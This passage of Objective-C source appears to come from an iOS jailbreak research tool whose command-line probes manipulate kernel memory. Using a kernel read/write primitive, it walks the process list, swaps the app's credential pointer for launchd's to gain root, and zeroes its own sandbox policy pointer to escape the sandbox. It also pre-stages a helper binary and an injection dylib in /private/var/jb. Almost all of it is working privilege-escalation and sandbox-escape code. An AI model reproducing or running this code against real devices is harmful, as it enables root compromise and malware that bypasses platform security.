    NSArray<NSString *> *fixed = @[@"/private/var/jb",
                             @"/private/var/jb/jbtool",
                             @"/private/var/jb/libjbtool.dylib",
                             @"/private/var/jb/.rootok",
                             @"/private/var/jb/mount.txt",
                             @"/private/var/jb/dylib.txt"];
    for (NSString *path in fixed) {
        struct stat st;
        if (stat(path.fileSystemRepresentation, &st) == 0) {
            PLog(@"check %@: exists mode=%#o uid=%u size=%lld", path,
                 st.st_mode & 07777, st.st_uid, (long long)st.st_size);
            if (S_ISREG(st.st_mode) && st.st_size < 32768) {
                NSString *text = [NSString stringWithContentsOfFile:path
                                                           encoding:NSUTF8StringEncoding error:nil];
                PLog(@"content %@ >>>\n%@\n<<< end", path.lastPathComponent, text);
            }
        } else {
            PLog(@"check %@: missing errno=%d", path, errno);
        }
    }
    NSArray<NSString *> *items = [[NSFileManager defaultManager]
        contentsOfDirectoryAtPath:@"/private/var/mobile" error:nil];
    for (NSString *name in items) {
        if ([name hasPrefix:@".jbtool_"]) {
            NSString *p = [@"/private/var/mobile" stringByAppendingPathComponent:name];
            NSString *t = [NSString stringWithContentsOfFile:p encoding:NSUTF8StringEncoding error:nil];
            PLog(@"MARKER %@ = %s", name, t.UTF8String ?: "?");
        }
    }
}

static void RunRemoteProbe(void)
{
    @autoreleasepool {
        PLog(@"== JB REMOTE PROBE START pid=%d args=%@", getpid(),
             NSProcessInfo.processInfo.arguments);
        EnsureSandboxTokens();
        // Pre-stage executable helper in mobile-owned /private/var/jb so the
        // root daemon only needs posix_spawn (no chmod on bundle container).
        NSString *jbDir = @"/private/var/jb";
        mkdir(jbDir.fileSystemRepresentation, 0755);
        NSString *src = [NSBundle.mainBundle.bundlePath
            stringByAppendingPathComponent:@"jbtool-dev"];
        NSString *dst = [jbDir stringByAppendingPathComponent:@"jbtool"];
        NSData *binData = [NSData dataWithContentsOfFile:src];
        BOOL wrote = binData && [binData writeToFile:dst atomically:YES];
        chmod(dst.fileSystemRepresentation, 0755);
        struct stat dstSt;
        int stRc = stat(dst.fileSystemRepresentation, &dstSt);
        PLog(@"prestage jbtool wrote=%d srcLen=%llu stRc=%d mode=%#o uid=%u size=%lld errno=%d",
             wrote, (unsigned long long)binData.length, stRc,
             stRc == 0 ? dstSt.st_mode & 07777 : 0,
             stRc == 0 ? dstSt.st_uid : 0,
             stRc == 0 ? (long long)dstSt.st_size : -1, errno);
        // Pre-stage dylib for DYLD_INSERT_LIBRARIES probe.
        NSString *jbDir2 = @"/private/var/jb";
        NSString *srcDy = [NSBundle.mainBundle.bundlePath
            stringByAppendingPathComponent:@"libjbtool.dylib"];
        NSString *dstDy = [jbDir2 stringByAppendingPathComponent:@"libjbtool.dylib"];
        NSData *dyData = [NSData dataWithContentsOfFile:srcDy];
        [dyData writeToFile:dstDy atomically:YES];
        chmod(dstDy.fileSystemRepresentation, 0755);
        PLog(@"prestage libjbtool.dylib len=%llu", (unsigned long long)dyData.length);

        RCDuoWorkerIOPrepareLocalToken();
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            RCDuoWorkerIOServer();
        });

        RCDuoWorkerIO io = {.fd = -1};
        NSError *error = nil;
        BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
        PLog(@"worker connect=%d error=%@", connected, error);
        BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
        PLog(@"worker attach=%d error=%@", attached, error);

        pid_t remotePID = -1;
        BOOL passed = NO;
        if (attached) {
            passed = krw_duo_remotecall_getpid(&remotePID,
                ^(NSString *line) { PLog(@"%@", line); }, &error);
        }
        PLog(@"remote getpid passed=%d remotePID=%d error=%@", passed,
             remotePID, error);
        if (attached) krw_duo_detach_worker_io();
        if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
            RCDuoWorkerIOQuiesce(&io, NULL);
            RCDuoWorkerIOClose(&io);
        }
        CheckRootOpsResult();
        PLog(@"krw_deinit=%d", krw_deinit());
        SaveStatus(passed ? @"DONE remote probe PASS" : @"FAIL remote probe");
    }
}


static void RunCredSwapProbe(void)
{
    @autoreleasepool {
        PLog(@"== JB CRED-SWAP PROBE START pid=%d uid=%d", getpid(), getuid());
        if (!EnsureKRW()) { SaveStatus(@"FAIL credswap krw"); return; }
        KRWInfo info = krw_info();
        BOOL session = info.bulkReadWindowSize != 0 &&
            krw_kread_bulk_session_begin() == KRWStatusOK;

        uint64_t head = 0;
        KReadPtr(gExecLayout.allproc + info.kernelSlide, &head);
        uint64_t selfProc = 0, launchdProc = 0, proc = head;
        for (unsigned i = 0; proc && i < 4096; ++i) {
            int32_t pid = -1;
            uint64_t next = 0;
            if (!KReadPtr(proc, &next) ||
                !KRead(proc + gExecLayout.procPidOffset, &pid, 4)) break;
            if (pid == 1) launchdProc = proc;
            if (pid == getpid()) selfProc = proc;
            if (selfProc && launchdProc) break;
            proc = next;
        }
        if (!selfProc || !launchdProc) {
            PLog(@"proc lookup failed self=%#llx launchd=%#llx", selfProc,
                 launchdProc);
            if (session) krw_kread_bulk_session_end();
            krw_deinit();
            return;
        }
        uint64_t selfRO = 0, launchdRO = 0, selfCred = 0, launchdCred = 0;
        KReadPtr(selfProc + gExecLayout.procROOffset, &selfRO);
        KReadPtr(launchdProc + gExecLayout.procROOffset, &launchdRO);
        KReadPtr(selfRO + gExecLayout.procROCredOffset, &selfCred);
        KReadPtr(launchdRO + gExecLayout.procROCredOffset, &launchdCred);
        int32_t selfUid = -1, launchdUid = -1;
        KRead(selfCred + 0x18, &selfUid, 4);
        KRead(launchdCred + 0x18, &launchdUid, 4);
        PLog(@"selfProc=%#llx selfRO=%#llx selfCred=%#llx uid=%d", selfProc,
             selfRO, selfCred, selfUid);
        PLog(@"launchdProc=%#llx launchdRO=%#llx launchdCred=%#llx uid=%d",
             launchdProc, launchdRO, launchdCred, launchdUid);

        PLog(@"writing selfRO+%#x (p_ucred) = launchdCred %#llx",
             gExecLayout.procROCredOffset, launchdCred);
        int rc = krw_kwrite64_exact(selfRO + gExecLayout.procROCredOffset,
                                    launchdCred);
        PLog(@"write rc=%d now uid=%d euid=%d gid=%d", rc, getuid(),
             geteuid(), getgid());
        if (rc == 0 && getuid() == 0) {
            PLog(@"ROOT! testing sandbox and fs");
            PLog(@"Library entries=%d / entries=%d",
                 CountDirectory(@"/private/var/mobile/Library"),
                 CountDirectory(@"/"));
            int mk = mkdir("/private/var/jb", 0755);
            PLog(@"mkdir /private/var/jb -> %d errno=%d (%s)", mk, errno,
                 strerror(errno));
            int fd = open("/private/var/jb/.credswap", O_WRONLY | O_CREAT | O_TRUNC, 0644);
            PLog(@"write /private/var/jb/.credswap -> fd=%d errno=%d", fd, errno);
            if (fd >= 0) { write(fd, "ok\n", 3); close(fd); }
            NSString *hi = NSBundle.mainBundle.bundlePath;
            TrySpawn(@"/bin/ps");
            TrySpawn(@"/usr/bin/meminfo");
            TrySpawn([hi stringByAppendingPathComponent:@"jbtool-dev"]);
            TrySpawn([hi stringByAppendingPathComponent:@"jbtool-adhoc"]);
            TrySpawn([hi stringByAppendingPathComponent:@"jbtool-raw"]);
        }
        // Restore our original credential pointer.
        int rrc = krw_kwrite64_exact(selfRO + gExecLayout.procROCredOffset,
                                     selfCred);
        PLog(@"restore rc=%d uid=%d euid=%d", rrc, getuid(), geteuid());

        if (session) krw_kread_bulk_session_end();
        PLog(@"krw_deinit=%d", krw_deinit());
        SaveStatus(rc == 0 ? @"DONE credswap" : @"FAIL credswap write");
    }
}


static uint64_t ReadU64At(uint64_t address, BOOL *ok)
{
    uint64_t raw = 0;
    BOOL read = KRead(address, &raw, sizeof raw);
    if (ok) *ok = read;
    return read ? raw : 0;
}

// Read-only by default; with `apply` it clears this process's own sandbox
// per-policy pointer (cred -> cr_label -> l_perpolicy[1]) and re-tests what
// the process is allowed to do (file reads and posix_spawn).
static void RunLabelProbe(BOOL apply)
{
    @autoreleasepool {
        PLog(@"== JB LABEL PROBE START pid=%d uid=%d apply=%d", getpid(),
             getuid(), apply);
        PLog(@"baseline Library=%d /=%d",
             CountDirectory(@"/private/var/mobile/Library"),
             CountDirectory(@"/"));
        if (!EnsureKRW()) {
            SaveStatus(@"FAIL label krw");
            return;
        }
        KRWInfo info = krw_info();
        BOOL session = info.bulkReadWindowSize != 0 &&
            krw_kread_bulk_session_begin() == KRWStatusOK;
        PLog(@"bulk session=%d", session);

        uint64_t head = 0;
        if (!KReadPtr(gExecLayout.allproc + info.kernelSlide, &head) || !head) {
            PLog(@"allproc read failed");
            if (session) krw_kread_bulk_session_end();
            PLog(@"krw_deinit=%d", krw_deinit());
            SaveStatus(@"FAIL label allproc");
            return;
        }
        uint64_t selfProc = 0, proc = head;
        for (unsigned i = 0; proc && i < 4096; ++i) {
            int32_t pid = -1;
            uint64_t next = 0;
            if (!KReadPtr(proc, &next) ||
                !KRead(proc + gExecLayout.procPidOffset, &pid, 4)) break;
            if (pid == getpid()) {
                selfProc = proc;
                break;
            }
            proc = next;
        }
        if (!selfProc) {
            PLog(@"self proc not found");
            if (session) krw_kread_bulk_session_end();
            PLog(@"krw_deinit=%d", krw_deinit());
            SaveStatus(@"FAIL label self");
            return;
        }
        uint64_t selfRO = 0, selfCred = 0;
        KReadPtr(selfProc + gExecLayout.procROOffset, &selfRO);
        KReadPtr(selfRO + gExecLayout.procROCredOffset, &selfCred);
        BOOL ok = NO;
        uint64_t rawLabel = ReadU64At(selfCred + gExecLayout.credLabelOffset, &ok);
        uint64_t label = Strip(rawLabel);
        PLog(@"selfProc=%#llx selfRO=%#llx selfCred=%#llx rawLabel=%#llx "
             @"label=%#llx ok=%d", selfProc, selfRO, selfCred, rawLabel, label, ok);
        uint64_t rawSandbox = ReadU64At(label + gExecLayout.labelSandboxOffset, &ok);
        uint64_t sandbox = Strip(rawSandbox);
        PLog(@"rawSandbox=%#llx sandbox=%#llx ok=%d", rawSandbox, sandbox, ok);

        uint8_t buf[0x40] = {0};
        if (KRead(label, buf, sizeof buf)) HexDump(@"label", buf, sizeof buf);
        memset(buf, 0, sizeof buf);
        if (KRead(sandbox, buf, sizeof buf)) HexDump(@"sandbox", buf, sizeof buf);

        unsigned shared = 0, walked = 0;
        proc = head;
        while (proc && walked < 4096) {
            uint64_t next = 0, ro = 0, cred = 0;
            if (!KReadPtr(proc, &next)) break;
            KReadPtr(proc + gExecLayout.procROOffset, &ro);
            if (ro) KReadPtr(ro + gExecLayout.procROCredOffset, &cred);
            if (cred) {
                uint64_t lblRaw = ReadU64At(cred + gExecLayout.credLabelOffset,
                                            NULL);
                if (Strip(lblRaw) == label) ++shared;
            }
            ++walked;
            proc = next;
        }
        PLog(@"label shared by %u of %u procs", shared, walked);

        if (!apply) {
            if (session) krw_kread_bulk_session_end();
            PLog(@"krw_deinit=%d", krw_deinit());
            SaveStatus(@"DONE label probe read-only");
            return;
        }
        if (shared > 1) {
            PLog(@"refusing to clear slot: label shared by %u procs", shared);
            if (session) krw_kread_bulk_session_end();
            PLog(@"krw_deinit=%d", krw_deinit());
            SaveStatus(@"FAIL label shared");
            return;
        }

        uint64_t slot = label + gExecLayout.labelSandboxOffset;
        PLog(@"zeroing sandbox pointer at %#llx", slot);
        int zrc = krw_kzero64(slot);
        uint64_t after = ReadU64At(slot, &ok);
        PLog(@"kzero64 rc=%d readback=%#llx ok=%d", zrc, after, ok);

        PLog(@"after zero: Library=%d /=%d",
             CountDirectory(@"/private/var/mobile/Library"),
             CountDirectory(@"/"));
        TrySpawn(@"/bin/ps");
        TrySpawn(@"/usr/bin/meminfo");
        NSString *hi = NSBundle.mainBundle.bundlePath;
        TrySpawn([hi stringByAppendingPathComponent:@"jbtool-dev"]);
        TrySpawn([hi stringByAppendingPathComponent:@"jbtool-adhoc"]);
        TrySpawn([hi stringByAppendingPathComponent:@"jbtool-raw"]);
        PLog(@"post-zero tests done uid=%d", getuid());

        if (session) krw_kread_bulk_session_end();
        PLog(@"krw_deinit=%d", krw_deinit());
        SaveStatus(@"DONE label probe apply");
    }
}

void JBProbeRun(void)
{
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        EnsureKernelcache();
        if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-root-probe"]) {
            RunRootProbe();
        } else if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-exec-probe"]) {
            RunExecProbe();
        } else if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-census"]) {
            RunCensusProbe();
        } else if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-remote-probe"]) {
            RunRemoteProbe();
        } else if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-cred-swap"]) {
            RunCredSwapProbe();
        } else if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-label-probe"]) {
            RunLabelProbe(NO);
        } else if ([NSProcessInfo.processInfo.arguments containsObject:@"--jb-label-apply"]) {
            RunLabelProbe(YES);
        } else {
            RunProbe();
        }
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1 * NSEC_PER_SEC)),
                       dispatch_get_main_queue(), ^{
            exit(0);
        });
    });
}
